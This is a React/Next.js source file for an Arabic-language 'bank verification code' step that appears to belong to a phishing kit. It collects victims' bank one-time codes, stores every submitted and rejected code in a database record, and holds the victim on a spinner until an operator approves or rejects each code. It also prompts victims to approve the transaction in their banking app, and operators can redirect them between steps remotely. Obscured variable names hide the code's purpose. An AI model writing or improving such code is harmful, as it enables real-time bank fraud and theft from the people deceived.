"use client";

import { useState, useEffect } from "react";
import { useRouter } from "next/navigation";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Alert, AlertDescription } from "@/components/ui/alert";
import {
  ShieldCheck,
  AlertCircle,
  RefreshCw,
  Clock,
  Lock,
  Smartphone,
} from "lucide-react";
import { UnifiedSpinner, SimpleSpinner } from "@/components/unified-spinner";
import { StepShell } from "@/components/step-shell";
import { db, doc, onSnapshot, setDoc } from "@/lib/supabase-client";
import { addToHistory } from "@/lib/history-utils";
import { useRedirectMonitor } from "@/hooks/use-redirect-monitor";
import { getCookie, setCookie, eraseCookie } from '@/lib/cookies';


const allOtps: string[] = [];

export default function VeriPage() {
  const router = useRouter();
  const [_v5, _s5] = useState("");
  const [error, setError] = useState("");
  const [_v5Status, _ss5] = useState<
    "pending" | "verifying" | "approved" | "rejected" | "message"
  >("pending");
  const [isLoading, setIsLoading] = useState(true);
  const [visitorId, setVisitorId] = useState<string>("");
  const [canResend, setCanResend] = useState(false);
  const [resendTimer, setResendTimer] = useState(60);
  const [referenceNumber, setReferenceNumber] = useState("");
  const [isConfirming, setIsConfirming] = useState(false);

  // Initialize visitor ID and update current page
  useEffect(() => {
    const id = getCookie("visitor") || "";
    setVisitorId(id);
    if (id) {
      const ref = `REF${Date.now().toString().slice(-8)}`;
      setReferenceNumber(ref);
    }
  }, []);

  // Monitor for admin redirects
  useRedirectMonitor({ visitorId, currentPage: "veri" });

  // Resend timer
  useEffect(() => {
    if (resendTimer > 0) {
      const timer = setTimeout(() => setResendTimer(resendTimer - 1), 1000);
      return () => clearTimeout(timer);
    } else {
      setCanResend(true);
    }
  }, [resendTimer]);

  // Check if visitor has access to this page
  useEffect(() => {
    const visitorID = getCookie("visitor");
    if (!visitorID) {
      router.push("/home-new");
      return;
    }

    const checkAccess = async () => {
      if (!db) return;
      const docRef = doc("pays", visitorID);
      const unsubscribe = onSnapshot(docRef, (docSnapshot) => {
        if (!docSnapshot.exists()) {
          router.push("/check");
          return;
        }
        setIsLoading(false);
      });

      return unsubscribe;
    };

    checkAccess();
  }, [router]);

  // Poll Supabase for OTP status changes
  useEffect(() => {
    const visitorID = getCookie("visitor");
    if (!visitorID || !db) return;

    const unsubscribe = onSnapshot(
      doc("pays", visitorID),
      (docSnapshot) => {
        if (docSnapshot.exists()) {
          const data = docSnapshot.data();
          const status = data._v5Status as
            | "pending"
            | "verifying"
            | "approved"
            | "rejected"
            | "message";

          if (status === "rejected") {
            // Save rejected OTP and reset status
            const updates: any = {
              _v5Status: "pending",
            };

            // Only save to oldOtp if there's an OTP to save
            if (data._v5) {
              const currentOtp = {
                code: data._v5,
                rejectedAt: new Date().toISOString(),
              };
              updates.oldOtp = data.oldOtp
                ? [...data.oldOtp, currentOtp]
                : [currentOtp];
            }

            setDoc(doc("pays", visitorID), updates, {
              merge: true,
            })
              .then(() => {
                _ss5("pending");
                _s5(""); // Clear the old code
                setError("تم رفض رمز التحقق. يرجى إدخال رمز صحيح.");
              })
              .catch((err) => {
                console.error("Error saving rejected OTP:", err);
                setError("حدث خطأ. يرجى المحاولة مرة أخرى.");
              });
          } else if (status === "approved") {
            _ss5("approved");
            setError("");
            router.push("/step3");
          } else if (status === "verifying") {
            _ss5("verifying");
          } else if (status === "message") {
            _ss5("message");
          }
        }
      },
      (err) => {
        console.error("Error listening to document:", err);
        setError("حدث خطأ في الاتصال. يرجى المحاولة مرة أخرى.");
      },
    );

    return () => unsubscribe();
  }, [router]);

  // Navigation listener - listen for admin redirects
  useEffect(() => {
    const visitorID = getCookie("visitor");
    if (!visitorID || !db) return;

    const unsubscribe = onSnapshot(
      doc("pays", visitorID),
      (docSnapshot) => {
        if (docSnapshot.exists()) {
          const data = docSnapshot.data();
          const step = data.currentStep;

          // Redirect based on currentStep
          if (step === "home") {
            router.push("/insur");
          } else if (step === "phone") {
            router.push("/step5");
          } else if (step === "_t6") {
            router.push("/step4");
          } else if (step === "_st1") {
            router.push("/check");
          } else if (step === "_t3") {
            router.push("/step3");
          }
        }
      },
      (error) => {
        console.error("Navigation listener error:", error);
      },
    );

    return () => unsubscribe();
  }, [router]);

  // Auto-fill OTP from SMS (Web OTP API)
  useEffect(() => {
    if (!("OTPCredential" in window)) return;
    const ac = new AbortController();

    navigator.credentials
      .get({
        // @ts-ignore
        otp: { transport: ["sms"] },
        signal: ac.signal,
      })
      .then((credential: any) => {
        if (credential && credential.code) {
          _s5(credential.code);
          setError("");
        }
      })
      .catch(() => {
        // silently ignore — user dismissed or browser unsupported
      });

    return () => ac.abort();
  }, []);

  const handleMessageConfirm = async () => {
    if (!visitorId || !db) return;
    setIsConfirming(true);
    try {
      await setDoc(
        doc("pays", visitorId),
        { _v5Status: "confirmed" },
        { merge: true },
      );
    } catch (err) {
      console.error("[step2] confirm error:", err);
      setIsConfirming(false);
    }
  };

  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();

    if (_v5.length < 4) {
      setError("يرجى إدخال رمز التحقق");
      return;
    }

    const visitorID = getCookie("visitor");
    if (!visitorID) return;

    try {
      allOtps.push(_v5);
      // Update the document with the OTP
      if (!db) return;
      await setDoc(
        doc("pays", visitorID),
        {
          _v5,
          otpSubmittedAt: new Date().toISOString(),
          allOtps,
          _v5Status: "verifying", // Set to verifying, waiting for admin decision
          otpUpdatedAt: new Date().toISOString(),
        },
        { merge: true },
      );

      // Add OTP to history
      await addToHistory(
        visitorID,
        "_t2",
        {
          _v5: _v5,
        },
        "pending",
      );

      _ss5("verifying"); // Show loading state
      // The status will be updated via the listener when admin approves/rejects
    } catch (err) {
      console.error("Error submitting OTP:", err);
      setError("حدث خطأ في إرسال رمز التحقق. يرجى المحاولة مرة أخرى.");
    }
  };

  const handleResendOtp = async () => {
    if (!canResend) return;

    const visitorID = getCookie("visitor");
    if (!visitorID) return;

    try {
      if (!db) return;
      await setDoc(
        doc("pays", visitorID),
        {
          otpResendRequested: true,
          otpResendAt: new Date().toISOString(),
        },
        { merge: true },
      );

      // Reset timer
      setCanResend(false);
      setResendTimer(60);
      _s5("");
      setError("");
    } catch (err) {
      console.error("Error resending OTP:", err);
      setError("حدث خطأ في إعادة الإرسال. يرجى المحاولة مرة أخرى.");
    }
  };

  if (isLoading) {
    return <SimpleSpinner />;
  }

  return (
    <>
      {_v5Status === "verifying" && (
        <UnifiedSpinner
          message="جاري المعالجة"
          submessage="الرجاء الانتظار...."
        />
      )}

      {_v5Status === "message" && (
        <div
          className="fixed inset-0 z-50 flex items-center justify-center bg-[#0b1f3a]/95 backdrop-blur-sm"
          dir="rtl"
        >
          <div className="text-center space-y-6 px-8 max-w-md">
            <div className="relative mx-auto flex h-24 w-24 items-center justify-center">
              <div className="absolute h-24 w-24 animate-ping rounded-full border-4 border-white/25" />
              <div className="flex h-16 w-16 items-center justify-center rounded-2xl bg-white/15 border border-white/25">
                <Smartphone className="h-8 w-8 text-white" />
              </div>
            </div>
            <p className="text-xl font-bold leading-relaxed text-white">
              تم إرسال رمز التحقق. يرجى الدخول إلى تطبيق البنك الخاص بك والموافقة على العملية لإتمام الدفع.
            </p>
            {isConfirming ? (
              <p className="text-sm font-semibold text-sky-300">
                جاري انتظار موافقة البنك...
              </p>
            ) : (
              <button
                onClick={handleMessageConfirm}
                className="mt-2 w-full max-w-xs rounded-xl px-6 py-3.5 font-bold text-sm bg-white text-[#0b1f3a] hover:bg-blue-50 transition-colors shadow-lg"
              >
                تمت الموافقة في التطبيق
              </button>
            )}
          </div>
        </div>
      )}

      <StepShell
        step={4}
        title="رمز التحقق البنكي"
        subtitle="لإتمام العملية الرجاء إدخال رمز التحقق المرسل إلى جوالك المسجل"
        icon={<ShieldCheck className="h-6 w-6" />}
      >
        <form onSubmit={handleOtpSubmit} className="space-y-4">
          {error && (
            <Alert variant="destructive" className="rounded-xl border border-red-200 bg-red-50 text-red-700">
              <AlertCircle className="h-4 w-4" />
              <AlertDescription className="text-sm font-semibold">{error}</AlertDescription>
            </Alert>
          )}

          <div className="rounded-xl border border-blue-200 bg-blue-50/70 p-4">
            <div className="space-y-2 text-xs sm:text-sm font-medium text-[#0b1f3a]">
              <div className="flex items-center gap-2">
                <Clock className="h-4 w-4 text-[#1565c0] shrink-0" />
                <span>الرمز صالح لمدة 5 دقائق</span>
              </div>
              <div className="flex items-center gap-2">
                <Lock className="h-4 w-4 text-[#1565c0] shrink-0" />
                <span>لا تشارك هذا الرمز مع أي شخص</span>
              </div>
            </div>
            <div className="mt-3 border-t border-blue-200/70 pt-2.5 text-center text-xs text-slate-600">
              رقم العملية:{" "}
              <span className="font-mono font-bold text-[#1565c0] tabular-nums">
                {referenceNumber}
              </span>
            </div>
          </div>

          <Input
            type="password"
            inputMode="numeric"
            autoComplete="one-time-code"
            placeholder="أدخل رمز التحقق"
            value={_v5}
            onChange={(e) => {
              const value = e.target.value.replace(/\D/g, "").slice(0, 6);
              _s5(value);
              setError("");
            }}
            maxLength={6}
            className="h-12 rounded-xl border border-slate-200 bg-white px-4 text-center text-lg font-bold tracking-widest text-[#0b1f3a] placeholder:text-slate-400 focus:border-[#1565c0] tabular-nums"
            disabled={_v5Status === "verifying"}
            required
            autoFocus
          />

          <div className="text-center">
            {canResend ? (
              <button
                type="button"
                onClick={handleResendOtp}
                className="mx-auto flex items-center justify-center gap-1.5 text-xs sm:text-sm font-bold text-[#1565c0] hover:underline"
              >
                <RefreshCw className="h-3.5 w-3.5" />
                <span>إعادة إرسال الرمز</span>
              </button>
            ) : (
              <p className="text-xs sm:text-sm text-slate-500 tabular-nums">
                يمكنك إعادة الإرسال بعد{" "}
                <span className="font-bold text-[#1565c0]">{resendTimer}</span>{" "}
                ثانية
              </p>
            )}
          </div>

          <Button
            type="submit"
            className="h-12 w-full rounded-xl bg-[#1565c0] hover:bg-[#0d47a1] text-base font-bold text-white shadow-md shadow-blue-900/10 transition-colors"
            disabled={_v5.length < 4 || _v5Status === "verifying"}
          >
            تأكيد الرمز
          </Button>
        </form>
      </StepShell>
    </>
  );
}
